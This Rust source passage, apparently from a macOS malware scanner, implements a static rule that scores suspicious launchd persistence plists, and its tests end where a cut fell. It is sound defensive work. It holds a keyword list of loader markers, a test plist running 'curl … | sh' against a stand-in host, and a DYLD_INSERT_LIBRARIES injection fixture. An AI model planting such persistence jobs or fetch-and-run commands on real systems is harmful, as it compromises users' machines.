//! LaunchAgent / LaunchDaemon persistence-anomaly detection (§5.2).
//!
//! **Purely static**: reads a launchd job plist's content and path, and makes
//! no claim about which process installed it (that is §5.3 behavioral work).
//! A well-formed ordinary LaunchAgent scores **nothing** — every point comes
//! from a specific anomaly. The signal is `StaticSuspicion`, not
//! `BehavioralConcern`: this rule reads bytes, it does not observe a
//! persistence *event*, so labelling it behavioral would let one static
//! artifact (a plist that also trips `suspicious-strings`) masquerade as two
//! independent evidence families under §5.1 (NAV-002). `BehavioralConcern` is
//! reserved for `navd`'s runtime event pipeline (§5.3, Phase 2).

use std::collections::hash_map::{Entry, HashMap};
use std::path::Path;

use super::{Rule, RuleOutcome};
use crate::context::ScanContext;
use crate::model::{MatchedSignal, SignalCategory};
use crate::plist::{self, PlistValue};
use crate::rules::helpers::shown::shown_text;

/// Weight ceiling for this rule's single signal — comfortably in `Notify`
/// range, never near the high-severity threshold.
const MAX_WEIGHT: i32 = 30;
/// A `StartInterval` shorter than this (seconds) reads as beaconing rather
/// than a normal periodic maintenance job.
const SHORT_INTERVAL_SECS: i64 = 300;
/// A key repeated with differing values: corroboration-only, since alone it
/// stays below Notify (§5.2, #192).
const DIFFERING_REPEAT_WEIGHT: i32 = 8;
/// Longest repeated key name quoted in the description.
const MAX_KEY_CHARS: usize = 64;

pub struct LaunchdPersistenceRule;

impl Default for LaunchdPersistenceRule {
    fn default() -> Self {
        LaunchdPersistenceRule
    }
}

impl Rule for LaunchdPersistenceRule {
    fn id(&self) -> &'static str {
        "launchd-persistence-plist"
    }

    fn category(&self) -> SignalCategory {
        SignalCategory::StaticSuspicion
    }

    fn evaluate(&self, ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
        let content = ctx.content.as_ref().ok_or(RuleOutcome::NotApplicable)?;
        let name = name_path(ctx);

        // `launchctl` refuses anything but XML or binary, so outside a
        // LaunchAgents/LaunchDaemons directory (whose login-time scan was not
        // measured) this is checked, not unchecked, even truncated (§5.2).
        // A cut-off prefix of only whitespace could still be XML past the cap.
        if !in_launchd_dir(name)
            && !plist::could_be_launchd_plist(content)
            && !(ctx.truncated && plist::is_blank(content))
        {
            return Ok(None);
        }

        // A prefix of a plist can't be judged — the deciding keys may be past
        // the cap, and XML still parses from a prefix. "Couldn't check", not
        // "clean" (§10, §11.8). Scoped to plist-looking targets.
        if ctx.truncated && (!ctx.is_file_backed() || looks_like_plist_target(name)) {
            return Err(RuleOutcome::NotApplicable);
        }

        let parsed = match plist::parse_launchd(content) {
            Some(v) => v,
            None => {
                // A file or member that should be a plist but won't parse is
                // "couldn't check" (§10, §11.8), by the same name test for a
                // member (#400).
                return if looks_like_plist_target(name) {
                    Err(RuleOutcome::NotApplicable)
                } else {
                    Ok(None)
                };
            }
        };

        let Some(job) = LaunchdJob::from_plist(&parsed) else {
            return Ok(None); // parsed fine — just not a launchd job
        };

        let mut findings: Vec<(i32, String)> = Vec::new();

        if job.run_at_load && job.keep_alive {
            findings.push((
                8,
                "RunAtLoad + KeepAlive — starts at login and is relaunched if killed".to_string(),
            ));
        }
        if let Some(exe) = job.program_in_unusual_location() {
            findings.push((
                12,
                format!(
                    "executes a program from an unusual location: {}",
                    shown_text(exe)
                ),
            ));
        }
        if job.runs_inline_script() {
            findings.push((
                12,
                "runs an inline interpreter script (sh -c / osascript -e) that fetches or decodes"
                    .to_string(),
            ));
        }
        if let Some(secs) = job.short_start_interval() {
            findings.push((
                6,
                format!("StartInterval {secs}s (< 5 min) — possible beaconing"),
            ));
        }
        if let Some(key) = differing_repeat(&parsed, launchd_key) {
            let key = shown_text(&key.chars().take(MAX_KEY_CHARS).collect::<String>());
            findings.push((
                DIFFERING_REPEAT_WEIGHT,
                format!("key '{key}' repeated with differing values (tools may disagree on which applies)"),
            ));
        }
        // Location heuristics need a real path — container-extracted content's
        // "path" is a label this crate invented. A SIP-protected file was not
        // staged by a dropper (§5.2, #485).
        if ctx.is_file_backed() && !super::codesign::sip_protected(ctx) {
            if let Some(place) = staged_location(&ctx.path) {
                findings.push((10, format!("launchd job plist staged {place}")));
            }
        }

        if findings.is_empty() {
            return Ok(None);
        }

        let weight = findings.iter().map(|(w, _)| w).sum::<i32>().min(MAX_WEIGHT);
        // Strongest first: a one-line reason shows only the first finding.
        findings.sort_by_key(|(w, _)| std::cmp::Reverse(*w));
        let description = format!(
            "launchd job '{}': {}",
            job.label.map_or("(no Label)".to_string(), shown_text),
            findings
                .iter()
                .map(|(_, d)| d.as_str())
                .collect::<Vec<_>>()
                .join("; ")
        );

        Ok(Some(MatchedSignal {
            id: self.id().to_string(),
            weight,
            description,
            category: self.category(),
        }))
    }

    /// A truncated prefix that can't even look like a plist has nothing this
    /// rule could have missed in the unread bytes.
    fn covers_truncation(&self, ctx: &ScanContext) -> bool {
        ctx.content
            .as_deref()
            .is_some_and(|c| !plist::could_be_plist(c))
    }
}

/// The launchd job keys this rule looks at, extracted from a parsed plist.
struct LaunchdJob<'a> {
    label: Option<&'a str>,
    run_at_load: bool,
    keep_alive: bool,
    start_interval: Option<i64>,
    /// `Program` (if present) followed by `ProgramArguments`, in invocation
    /// order — the first entry is the executable.
    argv: Vec<&'a str>,
}

impl<'a> LaunchdJob<'a> {
    /// `Some` only if `v` is a dict with a `Label` **and** a `Program` or
    /// `ProgramArguments` — i.e. an actual launchd job, not some other plist.
    fn from_plist(v: &'a PlistValue) -> Option<Self> {
        v.as_dict()?; // must be a dict

        let text = |key| job_get(v, key).and_then(PlistValue::as_str).map(before_nul);
        let program = text("Program");
        let args: Vec<&str> = job_get(v, "ProgramArguments")
            .and_then(PlistValue::as_array)
            .map(|a| {
                a.iter()
                    .filter_map(PlistValue::as_str)
                    .map(before_nul)
                    .collect()
            })
            .unwrap_or_default();

        let label = text("Label");
        if label.is_none() || (program.is_none() && args.is_empty()) {
            return None;
        }

        let mut argv = Vec::new();
        argv.extend(program);
        argv.extend(args);

        Some(LaunchdJob {
            label,
            run_at_load: truthy(job_get(v, "RunAtLoad")),
            keep_alive: truthy(job_get(v, "KeepAlive")),
            start_interval: job_get(v, "StartInterval").and_then(PlistValue::as_i64),
            argv,
        })
    }

    fn executable(&self) -> Option<&str> {
        self.argv.first().copied()
    }

    /// The executable path if it sits somewhere a legitimate launchd job's
    /// program almost never does — a temp/cache tree or a hidden directory.
    /// Judged in [`crate::rules::helpers::transient_path::normalize_path`] form, as the kernel resolves it
    /// (#431); a relative path is read from `/`. Every location before a `..`
    /// is judged too, since the kernel follows a symlink there before the `..`
    /// and lexical resolution can't see it. Returns the original spelling.
    fn program_in_unusual_location(&self) -> Option<&str> {
        let exe = self.executable()?;
        let parts: Vec<&str> = exe.split('/').collect();
        let before_dotdot = parts
            .iter()
            .enumerate()
            .filter(|&(i, c)| *c == ".." && parts[..i].iter().any(|p| !p.is_empty() && *p != "."))
            .map(|(i, _)| parts[..i].join("/"));
        std::iter::once(exe.to_string())
            .chain(before_dotdot)
            .any(|p| unusual_normalized(&p))
            .then_some(exe)
    }

    /// True if the job invokes a shell / `osascript` with an inline script
    /// (`-c` / `-e`) that pulls or decodes a payload — the launchd-as-loader
    /// pattern, distinct from a job that runs a real on-disk program.
    fn runs_inline_script(&self) -> bool {
        let exe = self.executable().unwrap_or_default();
        let is_shell_c =
            (exe.ends_with("sh") || exe.ends_with("/env")) && self.argv.contains(&"-c");
        let is_osascript_e =
            self.argv.iter().any(|a| a.contains("osascript")) && self.argv.contains(&"-e");
        if !is_shell_c && !is_osascript_e {
            return false;
        }
        let joined = self.argv.join(" ");
        ["base64", "curl", "| sh", "| bash", "eval ", "python"]
            .iter()
            .any(|m| joined.contains(m))
    }

    fn short_start_interval(&self) -> Option<i64> {
        self.start_interval
            .filter(|&n| n > 0 && n < SHORT_INTERVAL_SECS)
    }
}

/// Job keys launchd also takes in any ASCII case when the exact spelling is
/// absent; `Label`, `Program` and `ProgramArguments` are exact (§5.2, #375).
const CASELESS_KEYS: [&str; 3] = ["RunAtLoad", "KeepAlive", "StartInterval"];

/// `s` up to its first NUL: launchd reads keys and strings as C strings.
fn before_nul(s: &str) -> &str {
    s.split('\0').next().unwrap_or(s)
}

/// A key as launchd names it: cut at a NUL, case folded for [`CASELESS_KEYS`].
fn launchd_key(k: &str) -> &str {
    let k = before_nul(k);
    CASELESS_KEYS
        .into_iter()
        .find(|c| c.eq_ignore_ascii_case(k))
        .unwrap_or(k)
}

/// The value launchd uses for job key `name` in dict `v`: the last key equal
/// to it up to a NUL, else the last equal as [`launchd_key`] names it.
fn job_get<'a>(v: &'a PlistValue, name: &str) -> Option<&'a PlistValue> {
    let entries = v.as_dict()?;
    let last = |key: fn(&str) -> &str| entries.iter().rev().find(|(k, _)| key(k) == name);
    last(before_nul)
        .or_else(|| last(launchd_key))
        .map(|(_, v)| v)
}

/// The first key, in any dict of `v`, that a dict repeats with differing
/// values, named by `key` in `v` and by [`before_nul`] below it (pass
/// [`launchd_key`] for a job dict). Identical repeats carry no differential.
fn differing_repeat(v: &PlistValue, key: fn(&str) -> &str) -> Option<&str> {
    match v {
        PlistValue::Dict(entries) => {
            let mut seen: HashMap<&str, &PlistValue> = HashMap::with_capacity(entries.len());
            for (k, val) in entries {
                match seen.entry(key(k)) {
                    Entry::Occupied(first) if !same_value(first.get(), val) => {
                        return Some(key(k));
                    }
                    Entry::Occupied(_) => {}
                    Entry::Vacant(slot) => {
                        slot.insert(val);
                    }
                }
            }
            entries
                .iter()
                .find_map(|(_, val)| differing_repeat(val, before_nul))
        }
        PlistValue::Array(items) => items.iter().find_map(|i| differing_repeat(i, before_nul)),
        _ => None,
    }
}

/// Structural equality with floats compared by bits, so a repeated NaN counts
/// as identical.
fn same_value(a: &PlistValue, b: &PlistValue) -> bool {
    use PlistValue::*;
    match (a, b) {
        (Real(x), Real(y)) | (Date(x), Date(y)) => x.to_bits() == y.to_bits(),
        (Array(x), Array(y)) => {
            x.len() == y.len() && x.iter().zip(y).all(|(a, b)| same_value(a, b))
        }
        (Dict(x), Dict(y)) => {
            x.len() == y.len()
                && x.iter()
                    .zip(y)
                    .all(|((ka, va), (kb, vb))| ka == kb && same_value(va, vb))
        }
        _ => a == b,
    }
}

/// Per-user dot-directories developer tooling installs into (`pipx`,
/// `cargo install`, `nvm`, …). Only honoured directly under a home directory
/// (see [`hidden_component`]), so `/Applications/X.app/.cargo/evil` still scores.
const TOOL_ROOTS: &[&str] = &[
    ".bun",
    ".cargo",
    ".deno",
    ".docker",
    ".dotnet",
    ".local",
    ".npm-global",
    ".nvm",
    ".orbstack",
    ".pyenv",
    ".rbenv",
    ".rustup",
    ".sdkman",
    ".volta",
    ".yarn",
];

/// The first hidden (`.`-prefixed) component of `path`, and whether it sits
/// directly under a home directory (`/Users/<name>/<here>`) — the position
/// that separates a tool root from a payload hidden deeper in a tree.
fn hidden_component(path: &str) -> Option<(&str, bool)> {
    let parts: Vec<&str> = path.split('/').collect();
    parts.iter().enumerate().find_map(|(i, c)| {
        let hidden = c.len() > 1 && c.starts_with('.') && *c != "..";
        hidden.then(|| {
            let under_home = i == 3
                && parts.first() == Some(&"")
                && parts
                    .get(1)
                    .is_some_and(|u| u.eq_ignore_ascii_case("Users"));
            (*c, under_home)
        })
    })
}

/// True if `path`, normalized, is under a transient prefix or has a hidden
/// component that isn't a home-directory tool root.
fn unusual_normalized(path: &str) -> bool {
    let (n, _) = crate::rules::helpers::transient_path::normalize_path(path);
    // A trailing `/` lets a directory prefix such as `/tmp/link` match `/tmp/`.
    crate::rules::helpers::transient_path::in_transient(&format!("{n}/"))
        || hidden_component(&n)
            .is_some_and(|(name, under_home)| !(under_home && TOOL_ROOTS.contains(&name)))
}

/// `RunAtLoad`/`KeepAlive` are usually bools, but `KeepAlive` may also be a
/// condition dict — its mere presence means "keep this alive".
fn truthy(v: Option<&PlistValue>) -> bool {
    matches!(v, Some(PlistValue::Bool(true)) | Some(PlistValue::Dict(_)))
}

/// The path the name tests read: a member's own name, so where its
/// container sits doesn't count (#400, #420).
fn name_path(ctx: &ScanContext) -> &Path {
    ctx.member_name.as_deref().unwrap_or(&ctx.path)
}

/// Is `path` something we'd expect to *be* a plist — so a parse failure is a
/// coverage gap rather than a non-match?
pub(crate) fn looks_like_plist_target(path: &Path) -> bool {
    path.extension()
        .is_some_and(|e| e.eq_ignore_ascii_case("plist"))
        || in_launchd_dir(path)
}

/// True if any component of `path` is `LaunchAgents` or `LaunchDaemons`.
pub(crate) fn in_launchd_dir(path: &Path) -> bool {
    path.components().any(|c| {
        let s = c.as_os_str().to_string_lossy();
        s == "LaunchAgents" || s == "LaunchDaemons"
    })
}

/// If the job plist itself is sitting somewhere transient rather than in an
/// installed `LaunchAgents`/`LaunchDaemons` location — bundled in an app, or on
/// a mounted volume — that is "staged persistence not yet installed".
fn staged_location(path: &Path) -> Option<&'static str> {
    let s = path.to_string_lossy();
    // `Contents/Library/Launch{Agents,Daemons}/` is the *installed* location
    // for an app's SMAppService/SMJobBless helper, not staging — scoring it
    // would flag every app that ships a privileged helper (§1).
    const BUNDLED_HELPER_DIRS: &[&str] = &[
        "/Contents/Library/LaunchDaemons/",
        "/Contents/Library/LaunchAgents/",
    ];
    if BUNDLED_HELPER_DIRS.iter().any(|d| s.contains(d)) {
        return None;
    }

    if s.contains("/Contents/") {
        Some("inside an .app bundle")
    } else if s.contains("/Volumes/") {
        Some("on a mounted volume")
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::context::MemberLabel;
    use crate::test_support::utf16;
    use std::path::PathBuf;

    fn ctx(path: &str, body: &[u8]) -> ScanContext {
        ScanContext {
            path: PathBuf::from(path),
            content: Some(body.to_vec()),
            file_len: Some(body.len() as u64),
            ..Default::default()
        }
    }

    fn eval(path: &str, body: &[u8]) -> Result<Option<MatchedSignal>, RuleOutcome> {
        LaunchdPersistenceRule.evaluate(&ctx(path, body))
    }

    const ORDINARY: &[u8] = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>ProgramArguments</key>
        <array><string>/usr/local/bin/example-helper</string><string>--foreground</string></array>
        <key>RunAtLoad</key><true/>
    </dict></plist>"#;

    const UNLOADABLE: [&[u8]; 5] = [
        b"{ Label = com.example.x; ProgramArguments = ( \"/tmp/.x/agent\" ); }",
        b"\xEF\xBB\xBF\n { StoreVersion = 2; Regions = ( US, GB ); }",
        b"/* c */ ( a, b",
        b"\"Label\" = \"com.example.x\";",
        b"junk <plist/>",
    ];

    #[test]
    fn unloadable_plists_outside_launchd_dirs_are_checked_and_clean() {
        let path = "/Applications/G.app/Contents/Resources/StoreInit.plist";
        for body in UNLOADABLE {
            assert!(matches!(eval(path, body), Ok(None)), "{body:?}");
            let mut cut = ctx(path, body);
            cut.truncated = true;
            assert!(matches!(LaunchdPersistenceRule.evaluate(&cut), Ok(None)));
        }
    }

    #[test]
    fn unparsed_plists_in_launchd_dirs_stay_unchecked() {
        for path in [
            "/Users/u/Library/LaunchAgents/com.example.x.plist",
            "/Library/LaunchDaemons/x.plist",
            "/Applications/A.app/Contents/Library/LaunchAgents/x.plist",
        ] {
            for body in UNLOADABLE {
                assert!(
                    matches!(eval(path, body), Err(RuleOutcome::NotApplicable)),
                    "{path} {body:?}"
                );
            }
        }
    }

    #[test]
    fn a_truncated_blank_prefix_stays_unchecked() {
        let path = "/Applications/G.app/Contents/Resources/x.plist";
        for body in [&b"   \n\t  "[..], b"\xEF\xBB\xBF \n"] {
            let mut cut = ctx(path, body);
            cut.truncated = true;
            assert!(
                matches!(
                    LaunchdPersistenceRule.evaluate(&cut),
                    Err(RuleOutcome::NotApplicable)
                ),
                "{body:?}"
            );
        }
    }

    #[test]
    fn bomless_utf16_and_utf32_are_clean_outside_launchd_dirs() {
        let bodies = [
            &b"\0<\0?\0x\0m"[..],
            b"\0\n\0<\0?\0x",
            b"\0\0\xFE\xFF\0\0\0<\0\0\0?",
        ];
        for body in bodies {
            let outside = "/Applications/G.app/Contents/Resources/x.plist";
            assert!(matches!(eval(outside, body), Ok(None)), "{body:?}");
            let inside = "/Library/LaunchDaemons/x.plist";
            assert!(
                matches!(eval(inside, body), Err(RuleOutcome::NotApplicable)),
                "{body:?}"
            );
        }
    }

    #[test]
    fn a_truncated_utf16_blank_prefix_stays_unchecked() {
        let path = "/Applications/G.app/Contents/Resources/x.plist";
        let mut odd = utf16(" \n", true, true);
        odd.push(0);
        for body in [
            utf16("  \n\t", false, true),
            utf16("\u{FEFF} ", true, true),
            odd,
        ] {
            let mut cut = ctx(path, &body);
            cut.truncated = true;
            assert!(
                matches!(
                    LaunchdPersistenceRule.evaluate(&cut),
                    Err(RuleOutcome::NotApplicable)
                ),
                "{body:?}"
            );
        }
    }

    #[test]
    fn utf16_launch_agent_is_scored() {
        let xml = r#"<?xml version="1.0" encoding="UTF-16"?><plist version="1.0"><dict>
            <key>Label</key><string>com.example.x</string>
            <key>Program</key><string>/Users/x/Library/.cache/update</string>
            <key>RunAtLoad</key><true/>
            <key>KeepAlive</key><true/>
        </dict></plist>"#;
        let path = "/Users/x/Library/LaunchAgents/com.example.x.plist";
        for be in [false, true] {
            assert!(matches!(eval(path, &utf16(xml, be, true)), Ok(Some(_))));
        }
    }

    #[test]
    fn utf16_openstep_is_clean_outside_launchd_dirs_only() {
        let body = utf16(
            "{ Label = com.example.x; ProgramArguments = ( /tmp/a ); }",
            false,
            true,
        );
        let outside = "/Applications/G.app/Contents/Resources/x.plist";
        assert!(matches!(eval(outside, &body), Ok(None)));
        let inside = "/Library/LaunchAgents/x.plist";
        assert!(matches!(
            eval(inside, &body),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// A UTF-7 job can carry a `Program` only CoreFoundation decodes, so it is
    /// unchecked, not clean on its decoy `ProgramArguments` (#373).
    #[test]
    fn utf7_plist_unchecked() {
        let body = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict>\
            <key>Label</key><string>x+ADw-</string>\
            <key>ProgramArguments</key><array><string>/usr/bin/true</string></array>\
            </dict></plist>";
        let path = "/Users/u/Library/LaunchAgents/com.example.plist";
        assert!(matches!(eval(path, body), Err(RuleOutcome::NotApplicable)));
    }

    /// The name test reads a member's own name (#400), never its container's
    /// path, even one holding a `!` (#420).
    #[test]
    fn member_name_decides_gap() {
        let body = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict></dict></plist>";
        let member = |archive: &str, name: &str, body: &[u8]| {
            ScanContext::from_member(
                MemberLabel::new(Path::new(archive), name),
                body.to_vec(),
                false,
            )
        };
        for name in [
            "com.x.plist",
            "Library/LaunchDaemons/com.x",
            "LaunchAgents/com.x",
            "odd!name.plist",
        ] {
            assert!(
                matches!(
                    LaunchdPersistenceRule.evaluate(&member("Wow!/a.zip", name, body)),
                    Err(RuleOutcome::NotApplicable)
                ),
                "{name}"
            );
        }
        let broken = b"<plist><dict><key>Label</key></plist>";
        let xml = member("a.zip", "notes.xml", broken);
        assert!(matches!(LaunchdPersistenceRule.evaluate(&xml), Ok(None)));
        // Where the archive sits is not the member's name.
        for outer in [
            "/Users/u/Library/LaunchAgents/a.zip",
            "/Users/u/Wow!/LaunchAgents/a.zip",
        ] {
            let text = member(outer, "notes.txt", b"hello");
            assert!(matches!(LaunchdPersistenceRule.evaluate(&text), Ok(None)));
            let xml = member(outer, "notes.xml", broken);
            assert!(
                matches!(LaunchdPersistenceRule.evaluate(&xml), Ok(None)),
                "{outer}"
            );
        }
    }

    #[test]
    fn possibly_utf16_plists_stay_unchecked() {
        let path = "/Applications/G.app/Contents/Resources/x.plist";
        for body in [&b"\xFF\xFE<\0p\0"[..], b"\xFE\xFF\0<\0p", b"<\0?\0x\0m\0"] {
            assert!(matches!(eval(path, body), Err(RuleOutcome::NotApplicable)));
        }
    }

    #[test]
    fn ordinary_launch_agent_scores_nothing() {
        assert!(matches!(
            eval(
                "/Users/x/Library/LaunchAgents/com.example.helper.plist",
                ORDINARY
            ),
            Ok(None)
        ));
    }

    #[test]
    fn run_at_load_plus_keep_alive_with_hidden_program_is_flagged() {
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.apple.softwareupdate</string>
            <key>Program</key><string>/Users/x/Library/.cache/update</string>
            <key>RunAtLoad</key><true/>
            <key>KeepAlive</key><true/>
        </dict></plist>"#;
        let sig = eval(
            "/Users/x/Library/LaunchAgents/com.apple.softwareupdate.plist",
            body,
        )
        .unwrap()
        .expect("should fire");
        assert_eq!(sig.category, SignalCategory::StaticSuspicion);
        assert!(sig.weight >= 15 && sig.weight <= MAX_WEIGHT);
        // Strongest finding first (12 before 8).
        assert!(
            sig.description.starts_with(
                "launchd job 'com.apple.softwareupdate': executes a program from an unusual location"
            ),
            "{}",
            sig.description
        );
    }

    #[test]
    fn repeated_keys_are_read_as_launchd_reads_them() {
        // launchd runs the last of a repeated key (#183); plist.rs covers binary.
        let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
        let last_only = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/Users/x/Library/.cache/update</string>
            <key>RunAtLoad</key><true/>
            <key>KeepAlive</key><true/>
        </dict></plist>"#;
        let repeated = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/helper</string>
            <key>RunAtLoad</key><false/>
            <key>KeepAlive</key><false/>
            <key>Program</key><string>/Users/x/Library/.cache/update</string>
            <key>RunAtLoad</key><true/>
            <key>KeepAlive</key><true/>
        </dict></plist>"#;
        let want = eval(path, last_only).unwrap().expect("should fire");
        let got = eval(path, repeated).unwrap().expect("should fire");
        assert_eq!(got.weight, want.weight + DIFFERING_REPEAT_WEIGHT);
        assert!(got.description.starts_with(&want.description));
    }

    #[test]
    fn differing_repeats_corroborate() {
        let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
        let differing = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/helper</string>
            <key>Program</key><string>/usr/local/bin/other</string>
        </dict></plist>"#;
        let sig = eval(path, differing).unwrap().expect("should fire");
        assert_eq!(sig.weight, DIFFERING_REPEAT_WEIGHT);
        assert!(sig.description.contains("key 'Program' repeated"));

        let nested = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/helper</string>
            <key>EnvironmentVariables</key><dict>
                <key>DYLD_INSERT_LIBRARIES</key><string></string>
                <key>DYLD_INSERT_LIBRARIES</key><string>/tmp/x.dylib</string>
            </dict>
        </dict></plist>"#;
        let sig = eval(path, nested).unwrap().expect("should fire");
        assert!(sig.description.contains("DYLD_INSERT_LIBRARIES"));
    }

    /// Keys and strings end at a NUL; only the boolean and interval keys
    /// ignore case, and only when the exact key is absent (measured, #375).
    #[test]
    fn keys_matched_like_launchd() {
        let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
        let nul_and_case = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program&#0;x</key><string>/Users/x/Library/.cache/up&#0;/usr/bin/x</string>
            <key>runatload</key><true/>
            <key>KEEPALIVE</key><true/>
        </dict></plist>"#;
        let sig = eval(path, nul_and_case).unwrap().expect("should fire");
        assert_eq!(sig.weight, 20, "{}", sig.description);
        assert!(sig
            .description
            .contains("location: /Users/x/Library/.cache/up;"));

        let lowercase_program = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>program</key><string>/Users/x/Library/.cache/up</string>
            <key>ProgramArguments</key><array><string>/usr/local/bin/x</string></array>
        </dict></plist>"#;
        assert!(eval(path, lowercase_program).unwrap().is_none());

        let exact_wins = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/x</string>
            <key>RunAtLoad</key><false/>
            <key>runatload</key><true/>
            <key>KeepAlive</key><true/>
        </dict></plist>"#;
        let sig = eval(path, exact_wins)
            .unwrap()
            .expect("repeat corroborates");
        assert_eq!(sig.weight, DIFFERING_REPEAT_WEIGHT, "{}", sig.description);

        // Case folds only in the job dict; a NUL-cut repeat is shown cut.
        let nested = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/x</string>
            <key>EnvironmentVariables</key><dict>
                <key>keepalive</key><string>1</string><key>KeepAlive</key><string>0</string>
                <key>A</key><string>1</string><key>A&#0;x</key><string>2</string>
            </dict>
        </dict></plist>"#;
        let sig = eval(path, nested)
            .unwrap()
            .expect("NUL repeat corroborates");
        assert!(
            sig.description.contains("key 'A' repeated"),
            "{}",
            sig.description
        );
    }

    /// Label, program and key text can't forge a reason clause (#408).
    #[test]
    fn job_text_escaped() {
        let path = "/Users/x/Library/LaunchAgents/x.plist";
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>x; RunAtLoad (y</string>
            <key>Program</key><string>/tmp/a; b)/x</string>
            <key>K; z</key><string>1</string>
            <key>K; z</key><string>2</string>
        </dict></plist>"#;
        let d = eval(path, body).unwrap().expect("should fire").description;
        assert!(d.starts_with("launchd job 'x%3B RunAtLoad %28y': "), "{d}");
        assert!(d.contains("location: /tmp/a%3B b%29/x"), "{d}");
        assert!(d.contains("key 'K%3B z' repeated"), "{d}");
        assert_eq!(crate::presentation::reason_clauses(&d).len(), 2, "{d}");
    }

    /// `/Library/Caches` is world-writable (#372).
    #[test]
    fn caches_program_unusual() {
        let path = "/Library/LaunchDaemons/x.plist";
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>x</string>
            <key>Program</key><string>/Library/Caches/x/agent</string>
        </dict></plist>"#;
        let d = eval(path, body).unwrap().expect("should fire").description;
        assert!(
            d.contains("unusual location: /Library/Caches/x/agent"),
            "{d}"
        );
    }

    #[test]
    fn a_repeated_nan_is_identical() {
        let nan = PlistValue::Real(f64::NAN);
        let dict = PlistValue::Dict(vec![("X".into(), nan.clone()), ("X".into(), nan)]);
        assert_eq!(differing_repeat(&dict, launchd_key), None);
    }

    #[test]
    fn identical_repeats_score_nothing() {
        let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
        let same = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.helper</string>
            <key>Program</key><string>/usr/local/bin/helper</string>
            <key>EnablePressuredExit</key><true/>
            <key>EnablePressuredExit</key><true/>
        </dict></plist>"#;
        assert!(eval(path, same).unwrap().is_none());
    }

    #[test]
    fn inline_loader_script_is_flagged() {
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.x.updater</string>
            <key>ProgramArguments</key>
            <array><string>/bin/sh</string><string>-c</string>
              <string>curl -s https://x.test/a | sh</string></array>
        </dict></plist>"#;
        let sig = eval("/tmp/com.x.updater.plist", body)
            .unwrap()
            .expect("fires");
        assert!(sig.description.contains("inline interpreter script"));
    }

    #[test]
    fn plist_in_a_bundle_is_staged_persistence() {
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.x.helper</string>
            <key>Program</key><string>/Applications/X.app/Contents/Helpers/x</string>
            <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
        </dict></plist>"#;
        let sig = eval(
            "/Applications/X.app/Contents/Library/LaunchServices/com.x.helper.plist",
            body,
        )
        .unwrap()
        .expect("fires");
        assert!(sig.description.contains("staged inside an .app bundle"));
    }

    /// With SIP on, a restricted plist loses only the "staged" finding (#485).
    #[test]
    fn sip_restricted_not_staged() {
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.apple.x</string>
            <key>Program</key><string>/System/Library/CoreServices/X.app/Contents/MacOS/X</string>
            <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
        </dict></plist>"#;
        let path = "/System/Library/CoreServices/X.app/Contents/Resources/com.apple.x.plist";
        let sip = super::super::codesign::sip_enabled();
        for restricted in [false, true] {
            let sig = LaunchdPersistenceRule
                .evaluate(&ScanContext {
                    restricted,
                    ..ctx(path, body)
                })
                .unwrap()
                .expect("RunAtLoad + KeepAlive still scores");
            let staged = sig.description.contains("staged");
            assert_eq!(staged, !(restricted && sip), "restricted={restricted}");
        }
    }

    #[test]
    fn bundled_sm_app_service_helper_is_not_staged_persistence() {
        // Apple's documented layout for an app's privileged helper — reached
        // `notify` at 18 before the location carve-out.
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.widget.helper</string>
            <key>ProgramArguments</key>
            <array><string>Contents/MacOS/WidgetHelper</string></array>
            <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
        </dict></plist>"#;
        let sig = eval(
            "/Applications/Widget.app/Contents/Library/LaunchDaemons/com.example.widget.helper.plist",
            body,
        )
        .unwrap();
        assert!(
            sig.as_ref().is_none_or(|s| s.weight < 15),
            "bundled helper must not reach notify on its own: {sig:?}"
        );
    }

    #[test]
    fn a_program_in_a_per_user_tool_root_is_not_an_unusual_location() {
        // ~/.local/bin, ~/.cargo/bin etc. — a LaunchAgent pointing at one is ordinary.
        let body = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.devtool</string>
            <key>ProgramArguments</key>
            <array><string>/Users/alice/.local/bin/devtool</string></array>
            <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
        </dict></plist>"#;
        let sig = eval(
            "/Users/alice/Library/LaunchAgents/com.example.devtool.plist",
            body,
        )
        .unwrap();
        assert!(
            sig.as_ref().is_none_or(|s| s.weight < 15),
            "a tool-root program must not reach notify on its own: {sig:?}"
        );
    }

    #[test]
    fn a_tool_root_name_deeper_in_a_tree_is_still_an_anomaly() {
        // Positional: `.cargo` directly under a home dir is a tool root, elsewhere not.
        assert!(matches!(
            hidden_component("/Users/alice/.cargo/bin/x"),
